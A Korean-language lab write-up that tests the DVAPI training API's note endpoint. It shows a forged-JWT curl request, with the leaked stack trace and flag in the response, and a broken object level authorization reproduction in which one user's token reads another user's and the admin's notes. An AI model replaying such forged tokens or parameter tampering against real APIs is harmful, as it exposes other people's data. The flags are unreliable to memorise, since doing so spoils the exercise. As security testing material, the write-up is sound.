# payatu/DVAPI — GET /api/getNote?username=

A, B 각각 가입·로그인 후 서로 다른 note 게시(JWT 안의 userId/username도 서로 다름).

## (1) 무토큰

```
HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8

{"status":"error","message":"Authentication failed. No token supplied"}
```

## (1-b) 잘못된 토큰 (J4EH00N 리뷰, G3 재확인)

```
curl -i "http://127.0.0.1:3000/api/getNote?username=A" \
  -H "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjk5OTk5LCJ1c2VybmFtZSI6ImF0dGFja2VyIn0.fakesignature..."

HTTP/1.1 401 Unauthorized
Content-Type: application/json; charset=utf-8

{"status":"error","err":{"name":"JsonWebTokenError","message":"invalid signature"},
 "stack":"JsonWebTokenError: invalid signature\n    at .../jsonwebtoken/verify.js:171:19 ...",
 "message":"Sever Misconfiguration","flag":"flag{St4cK_tR4c3_eRR0R}"}
```
서명이 틀린 JWT, 구조가 깨진 토큰 둘 다 401로 거부된다(G3 PASS 유지). 다만 이 경로가 토큰 검증 예외를 그대로 응답에 흘려서 스택 트레이스와 별도 flag까지 노출된다 — 선정 근거와 무관한 별도 정보노출 결함으로 기록만 남긴다.

## (2) A 토큰 -> username=A

A 본인의 note가 정상적으로 반환됨.

## (3) A 토큰 -> username=B (BOLA 재현)

```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8

{"status":"success","note":"SECRET-NOTE-OF-B"}
```

추가로 `username=admin`으로 조회하면 `flag{bola_15_ev3rywh3r3}`까지 노출됐다. 원인은 토큰만 검증하고(`verifyToken`) 쿼리 파라미터 `username`과 토큰 안의 사용자를 비교하지 않기 때문이다. `Solution/dvapi-solution.md`가 이 흐름을 그대로 문서화하고 있다.
